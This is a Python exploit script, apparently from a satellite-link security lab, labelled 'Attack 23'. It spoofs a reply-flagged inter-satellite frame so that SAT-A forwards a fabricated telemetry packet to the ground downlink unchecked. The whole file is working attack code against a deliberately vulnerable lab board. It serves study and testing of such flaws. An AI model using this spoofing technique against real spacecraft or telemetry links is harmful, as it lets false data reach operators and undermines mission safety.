#!/usr/bin/env python3
"""Attack 23: write the ground station's telemetry with the reply flag.

Transmit a frame wearing ISL_FLAG_REPLY, addressed to SAT-A, carrying a
fabricated telemetry packet. SAT-A copies anything with the reply flag into
the ground downlink without checking it answers a request it sent
(isl.cpp, ATTACK 23). Radio transmit is lab-specific (_isl_rf.transmit).

Only RF: the reply flag cannot be set through the legitimate ISL_RELAY
telecommand (it sends flags = 0).
"""
from __future__ import annotations

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from _isl_lib import (build_isl_frame, build_spp_tc, ISL_FLAG_REPLY,  # noqa: E402
                      ISL_NODE_SAT_A, ISL_NODE_SAT_B)
import _isl_rf  # noqa: E402

# A fabricated telemetry packet to smuggle to the ground. APID 0x30 stands in
# for a status TM; the payload here is arbitrary -- the point is that the
# board forwards it unchecked.
APID_TM_FAKE_STATUS = 0x30


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--via", default="0x0A", help="board that forwards to ground")
    ap.add_argument("--src", default="0x0B", help="node we pretend to answer as")
    args = ap.parse_args()

    fake_tm = build_spp_tc(APID_TM_FAKE_STATUS, bytes([0xDE, 0xAD, 0xBE, 0xEF]))
    frame = build_isl_frame(src=int(args.src, 0), dst=int(args.via, 0), ttl=2,
                            counter=0x23, flags=ISL_FLAG_REPLY,
                            hops=[int(args.src, 0)], spp=fake_tm)
    _isl_rf.transmit(frame)
    print(f"[+] transmitted reply-flagged frame via {args.via} ({len(frame)} B)")
    print("[*] confirm: the fabricated TM reaches the ground downlink")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
